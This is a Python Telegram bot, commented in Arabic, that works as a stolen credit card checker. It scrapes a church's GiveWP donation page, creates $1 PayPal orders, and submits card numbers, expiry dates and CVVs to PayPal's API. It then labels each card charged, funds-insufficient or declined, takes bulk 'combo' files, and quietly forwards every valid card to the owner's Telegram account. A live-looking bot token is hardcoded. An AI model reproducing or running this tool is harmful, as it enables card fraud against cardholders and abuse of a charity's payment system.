import requests
import base64
import re
import time
import threading
import telebot
from user_agent import generate_user_agent
from requests_toolbelt.multipart.encoder import MultipartEncoder
from telebot import types

# --- إعدادات البوت ---
API_TOKEN = '8502584740:AAF4Aw5mhl9HS2q9KLZuxmqD5D7S0oHRBqY'
DEV_USERNAME = "@DRGAM"
GATEWAY_NAME = "PayPal_CVV_Custom [$1]"
OWNER_ID = 1427023555

bot = telebot.TeleBot(API_TOKEN)
user_stats = {}


def drgam_check(ccx):
    """النسخة الحديثة من بوابة DrGaM"""
    try:
        r = requests.Session()
        user = generate_user_agent()
        ccx = ccx.strip()
        parts = ccx.split("|")
        
        if len(parts) < 4:
            return "Invalid Format"
        
        n = parts[0]
        mm = parts[1]
        yy = parts[2]
        cvc = parts[3].strip()
        
        if "20" in yy:
            yy = yy.split("20")[1]
        
        headers = {
            'user-agent': user,
        }
        
        # الخطوة 1: الحصول على صفحة التبرع
        response = r.get('https://gracelandwest.org/membership/', cookies=r.cookies, headers=headers, timeout=60)
        
        # استخراج البيانات مع معالجة الأخطاء
        match1 = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text)
        match2 = re.search(r'name="give-form-id" value="(.*?)"', response.text)
        match3 = re.search(r'name="give-form-hash" value="(.*?)"', response.text)
        match4 = re.search(r'"data-client-token":"(.*?)"', response.text)
        
        if not all([match1, match2, match3, match4]):
            return "Gateway Error - Retry"
        
        id_form1 = match1.group(1)
        id_form2 = match2.group(1)
        nonec = match3.group(1)
        enc = match4.group(1)
        
        try:
            dec = base64.b64decode(enc).decode('utf-8')
            match5 = re.search(r'"accessToken":"(.*?)"', dec)
            if not match5:
                return "Gateway Error - Token"
            au = match5.group(1)
        except:
            return "Gateway Error - Decode"
        
        # الخطوة 2: إرسال طلب التبرع الأولي
        headers = {
            'origin': 'https://gracelandwest.org',
            'referer': 'https://gracelandwest.org/membership/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': id_form1,
            'give-form-id': id_form2,
            'give-form-title': '',
            'give-current-url': 'https://gracelandwest.org/membership/',
            'give-form-url': 'https://gracelandwest.org/membership/',
            'give-form-minimum': '1.00',
            'give-form-maximum': '999999.99',
            'give-form-hash': nonec,
            'give-price-id': '3',
            'give-recurring-logged-in-only': '',
            'give-logged-in-only': '1',
            '_give_is_donation_recurring': '0',
            'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
            'give-amount': '1.00',
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': 'DRGAM',
            'give_last': 'rights and',
            'give_email': 'drgam22@gmail.com',
            'card_name': 'drgam ',
            'card_exp_month': '',
            'card_exp_year': '',
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        
        r.post('https://gracelandwest.org/wp-admin/admin-ajax.php', cookies=r.cookies, headers=headers, data=data, timeout=60)
        
        # الخطوة 3: إنشاء الطلب
        mp_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://gracelandwest.org/membership/'),
            'give-form-url': (None, 'https://gracelandwest.org/membership/'),
            'give-form-minimum': (None, '1.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': mp_data.content_type,
            'origin': 'https://gracelandwest.org',
            'referer': 'https://gracelandwest.org/membership/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        }
        
        params = {'action': 'give_paypal_commerce_create_order'}
        
        response = r.post(
            'https://gracelandwest.org/wp-admin/admin-ajax.php',
            params=params,
            cookies=r.cookies,
            headers=headers,
            data=mp_data,
            timeout=60
        )
        
        try:
            tok = response.json()['data']['id']
        except:
            return "Gateway Error - Order"
        
        # الخطوة 4: تأكيد الدفع عبر PayPal
        headers = {
            'authority': 'cors.api.paypal.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-EG;q=0.8,en-US;q=0.7,en;q=0.6',
            'authorization': f'Bearer {au}',
            'braintree-sdk-version': '3.32.0-payments-sdk-dev',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'paypal-client-metadata-id': '7d9928a1f3f1fbc240cfd71a3eefe835',
            'referer': 'https://assets.braintreegateway.com/',
            'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': user,
        }
        
        json_data = {
            'payment_source': {
                'card': {
                    'number': n,
                    'expiry': f'20{yy}-{mm}',
                    'security_code': cvc,
                    'attributes': {
                        'verification': {
                            'method': 'SCA_WHEN_REQUIRED',
                        },
                    },
                },
            },
            'application_context': {
                'vault': False,
            },
        }
        
        r.post(
            f'https://cors.api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source',
            headers=headers,
            json=json_data,
            timeout=60
        )
        
        # الخطوة 5: الموافقة على الطلب
        mp_data2 = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://gracelandwest.org/membership/'),
            'give-form-url': (None, 'https://gracelandwest.org/membership/'),
            'give-form-minimum': (None, '1.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': mp_data2.content_type,
            'origin': 'https://gracelandwest.org',
            'referer': 'https://gracelandwest.org/membership/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        }
        
        params = {
            'action': 'give_paypal_commerce_approve_order',
            'order': tok,
        }
        
        response = r.post(
            'https://gracelandwest.org/wp-admin/admin-ajax.php',
            params=params,
            cookies=r.cookies,
            headers=headers,
            data=mp_data2,
            timeout=60
        )
        
        # تحليل النتيجة
        text = response.text
        
        # التحقق من الأخطاء أولاً
        if 'ORDER_NOT_APPROVED' in text:
            return 'Order Not Approved'
        elif 'DO_NOT_HONOR' in text:
            return "Do Not Honor"
        elif 'ACCOUNT_CLOSED' in text:
            return "Account Closed"
        elif 'PAYER_ACCOUNT_LOCKED_OR_CLOSED' in text:
            return "Account Closed"
        elif 'LOST_OR_STOLEN' in text:
            return "Lost Or Stolen"
        elif 'CVV2_FAILURE' in text:
            return "CVV Declined"
        elif 'SUSPECTED_FRAUD' in text:
            return "Suspected Fraud"
        elif 'INVALID_ACCOUNT' in text:
            return 'Invalid Account'
        elif 'REATTEMPT_NOT_PERMITTED' in text:
            return "Reattempt Not Permitted"
        elif 'ACCOUNT_BLOCKED_BY_ISSUER' in text or 'ACCOUNT BLOCKED BY ISSUER' in text:
            return "Account Blocked"
        elif 'PICKUP_CARD_SPECIAL_CONDITIONS' in text:
            return 'Pickup Card'
        elif 'PAYER_CANNOT_PAY' in text:
            return "Payer Cannot Pay"
        elif 'INSUFFICIENT_FUNDS' in text:
            return 'Insufficient Funds ✅'
        elif 'GENERIC_DECLINE' in text:
            return 'Generic Decline'
        elif 'COMPLIANCE_VIOLATION' in text:
            return "Compliance Violation"
        elif 'TRANSACTION_NOT_PERMITTED' in text or 'TRANSACTION_NOT PERMITTED' in text:
            return "Transaction Not Permitted"
        elif 'PAYMENT_DENIED' in text:
            return 'Payment Denied'
        elif 'INVALID_TRANSACTION' in text:
            return "Invalid Transaction"
        elif 'RESTRICTED_OR_INACTIVE_ACCOUNT' in text:
            return "Restricted Account"
        elif 'SECURITY_VIOLATION' in text:
            return 'Security Violation'
        elif 'DECLINED_DUE_TO_UPDATED_ACCOUNT' in text:
            return "Declined Updated Account"
        elif 'INVALID_OR_RESTRICTED_CARD' in text:
            return "Invalid Card"
        elif 'EXPIRED_CARD' in text:
            return "Expired Card"
        elif 'CRYPTOGRAPHIC_FAILURE' in text:
            return "Cryptographic Failure"
        elif 'TRANSACTION_CANNOT_BE_COMPLETED' in text:
            return "Transaction Cannot Be Completed"
        elif 'DECLINED_PLEASE_RETRY' in text:
            return "Declined Please Retry"
        elif 'TX_ATTEMPTS_EXCEED_LIMIT' in text:
            return "Exceed Limit"
        # التحقق من النجاح في النهاية
        elif 'true' in text or 'sucsess' in text or 'success' in text:
            return "Charged $1 ✅"
        else:
            try:
                result = response.json()['data']['error']
                return result
            except:
                return "Unknown Error"
                
    except Exception as e:
        return f"Error: {str(e)[:40]}"


def is_approved(result):
    """التحقق مما إذا كانت البطاقة ناجحة - فقط Charged و Insufficient Funds"""
    if result == "Charged $1 ✅":
        return True
    if result == "Insufficient Funds ✅":
        return True
    return False


def update_dashboard(chat_id, message_id, filename):
    """تحديث لوحة الإحصائيات كل ثانية"""
    while chat_id in user_stats and user_stats[chat_id]['running']:
        stats = user_stats[chat_id]
        current_card = stats.get('current_card', 'N/A')
        current_status = stats.get('current_status', 'Checking...')
        
        text = (
            f"<b>Gateway</b> {GATEWAY_NAME}\n"
            f"<b>By →</b> {DEV_USERNAME}\n\n"
            f"• <code>{current_card}</code> •\n"
            f"• <b>STATUS</b> ➜ {current_status} •\n"
            f"• <b>CHARGED</b> 💰 ➜ [ {stats['charged']} ] •\n"
            f"• <b>APPROVED</b> ✅ ➜ [ {stats['approved']} ] •\n"
            f"• <b>DECLINED</b> ❌ ➜ [ {stats['declined']} ] •\n"
            f"• <b>TOTAL</b> 💀 ➜ [ {stats['total']} ] •\n"
            f"• <b>CHECKED</b> ➜ [ {stats['checked']}/{stats['total']} ] •"
        )
        
        markup = types.InlineKeyboardMarkup()
        stop_btn = types.InlineKeyboardButton("🛑 STOP", callback_data=f"stop_{chat_id}")
        markup.add(stop_btn)
        
        try:
            bot.edit_message_text(text, chat_id, message_id, parse_mode='HTML', reply_markup=markup)
        except:
            pass
        time.sleep(1)


@bot.message_handler(commands=['start'])
def send_welcome(message):
    welcome_text = (
        "🔥 <b>PayPal CVV Checker Bot</b> 🔥\n\n"
        "<b>Commands:</b>\n"
        "<code>/pp</code> card - Check single card\n"
        "<b>Send file</b> - Check combo file\n\n"
        "<b>Example:</b>\n"
        "<code>/pp 4532123456789012|12|2025|123</code>\n\n"
        f"<b>Dev:</b> {DEV_USERNAME}"
    )
    bot.send_message(message.chat.id, welcome_text, parse_mode='HTML')


@bot.message_handler(commands=['pp'])
def check_single_card(message):
    """فحص بطاقة واحدة"""
    try:
        card = message.text.split(' ', 1)[1].strip()
    except:
        bot.reply_to(message, "❌ <b>خطأ!</b>\n\nالاستخدام الصحيح:\n<code>/pp 4532123456789012|12|2025|123</code>", parse_mode='HTML')
        return
    
    wait_msg = bot.reply_to(message, "⏳ جاري الفحص...")
    
    result = drgam_check(card)
    
    if is_approved(result):
        response_text = (
            f"✅ <b>APPROVED!</b>\n\n"
            f"<b>Card:</b> <code>{card}</code>\n"
            f"<b>Status:</b> {result}\n"
            f"<b>Gateway:</b> {GATEWAY_NAME}\n"
            f"<b>By:</b> {DEV_USERNAME}"
        )
        # إرسال للمالك
        if message.chat.id != OWNER_ID:
            try:
                bot.send_message(OWNER_ID, response_text, parse_mode='HTML')
            except:
                pass
    else:
        response_text = (
            f"❌ <b>DECLINED</b>\n\n"
            f"<b>Card:</b> <code>{card}</code>\n"
            f"<b>Status:</b> {result}\n"
            f"<b>Gateway:</b> {GATEWAY_NAME}"
        )
    
    bot.edit_message_text(response_text, message.chat.id, wait_msg.message_id, parse_mode='HTML')


@bot.message_handler(content_types=['document'])
def handle_docs(message):
    """معالجة ملفات الكومبو"""
    if not message.document.file_name.endswith('.txt'):
        bot.reply_to(message, "❌ يرجى إرسال ملف نصي (.txt) فقط.")
        return

    file_info = bot.get_file(message.document.file_id)
    downloaded_file = bot.download_file(file_info.file_path)
    
    cards = [c.strip() for c in downloaded_file.decode('utf-8').splitlines() if c.strip() and '|' in c]
    total = len(cards)
    filename = message.document.file_name
    
    if total == 0:
        bot.reply_to(message, "❌ الملف فارغ أو لا يحتوي على بطاقات صالحة!")
        return

    # تهيئة الإحصائيات
    user_stats[message.chat.id] = {
        'charged': 0,
        'approved': 0,
        'declined': 0,
        'total': total,
        'checked': 0,
        'running': True,
        'current_card': 'Starting...',
        'current_status': 'Initializing...'
    }

    # إرسال لوحة الإحصائيات الأولية
    initial_text = (
        f"<b>Gateway</b> {GATEWAY_NAME}\n"
        f"<b>By →</b> {DEV_USERNAME}\n\n"
        f"• <code>Starting...</code> •\n"
        f"• <b>STATUS</b> ➜ Initializing... •\n"
        f"• <b>CHARGED</b> 💰 ➜ [ 0 ] •\n"
        f"• <b>APPROVED</b> ✅ ➜ [ 0 ] •\n"
        f"• <b>DECLINED</b> ❌ ➜ [ 0 ] •\n"
        f"• <b>TOTAL</b> 💀 ➜ [ {total} ] •\n"
        f"• <b>CHECKED</b> ➜ [ 0/{total} ] •"
    )
    
    markup = types.InlineKeyboardMarkup()
    stop_btn = types.InlineKeyboardButton("🛑 STOP", callback_data=f"stop_{message.chat.id}")
    markup.add(stop_btn)
    
    msg = bot.reply_to(message, initial_text, parse_mode='HTML', reply_markup=markup)
    
    # بدء خيط التحديث
    threading.Thread(target=update_dashboard, args=(message.chat.id, msg.message_id, filename), daemon=True).start()

    # بدء عملية الفحص
    def process_cards():
        for card in cards:
            if not user_stats[message.chat.id]['running']:
                break
            
            user_stats[message.chat.id]['current_card'] = card
            user_stats[message.chat.id]['current_status'] = "Checking..."
            
            result = drgam_check(card)
            
            user_stats[message.chat.id]['current_status'] = result
            user_stats[message.chat.id]['checked'] += 1
            
            if is_approved(result):
                if "Charged" in result:
                    user_stats[message.chat.id]['charged'] += 1
                else:
                    user_stats[message.chat.id]['approved'] += 1
                
                # إرسال البطاقة الناجحة فوراً
                hit_text = (
                    f"✅ <b>HIT FOUND!</b>\n\n"
                    f"<b>Card:</b> <code>{card}</code>\n"
                    f"<b>Status:</b> {result}\n"
                    f"<b>Gateway:</b> {GATEWAY_NAME}\n"
                    f"<b>By:</b> {DEV_USERNAME}"
                )
                bot.send_message(message.chat.id, hit_text, parse_mode='HTML')
                
                # إرسال للمالك
                if message.chat.id != OWNER_ID:
                    try:
                        bot.send_message(OWNER_ID, hit_text, parse_mode='HTML')
                    except:
                        pass
            else:
                user_stats[message.chat.id]['declined'] += 1
            
            time.sleep(10)  # انتظار 10 ثواني بين كل فحص
        
        user_stats[message.chat.id]['running'] = False
        
        # ملخص نهائي
        stats = user_stats[message.chat.id]
        summary = (
            f"✅ <b>Checking Complete!</b>\n\n"
            f"<b>File:</b> {filename}\n"
            f"<b>Gateway:</b> {GATEWAY_NAME}\n\n"
            f"• <b>CHARGED</b> 💰 ➜ [ {stats['charged']} ]\n"
            f"• <b>APPROVED</b> ✅ ➜ [ {stats['approved']} ]\n"
            f"• <b>DECLINED</b> ❌ ➜ [ {stats['declined']} ]\n"
            f"• <b>TOTAL</b> ➜ [ {stats['total']} ]\n\n"
            f"<b>By:</b> {DEV_USERNAME}"
        )
        bot.send_message(message.chat.id, summary, parse_mode='HTML')

    threading.Thread(target=process_cards, daemon=True).start()


@bot.callback_query_handler(func=lambda call: call.data.startswith('stop_'))
def handle_stop(call):
    """معالجة زر الإيقاف"""
    chat_id = int(call.data.split('_')[1])
    if chat_id in user_stats:
        user_stats[chat_id]['running'] = False
        bot.answer_callback_query(call.id, "🛑 تم إيقاف الفحص!")
        bot.send_message(chat_id, "🛑 <b>تم إيقاف عملية الفحص.</b>", parse_mode='HTML')


@bot.message_handler(commands=['stop'])
def stop_checking(message):
    """إيقاف الفحص"""
    if message.chat.id in user_stats:
        user_stats[message.chat.id]['running'] = False
        bot.reply_to(message, "🛑 <b>تم إيقاف عملية الفحص.</b>", parse_mode='HTML')
    else:
        bot.reply_to(message, "❌ لا توجد عملية فحص جارية.")


print("🔥 Bot is running...")
bot.infinity_polling()
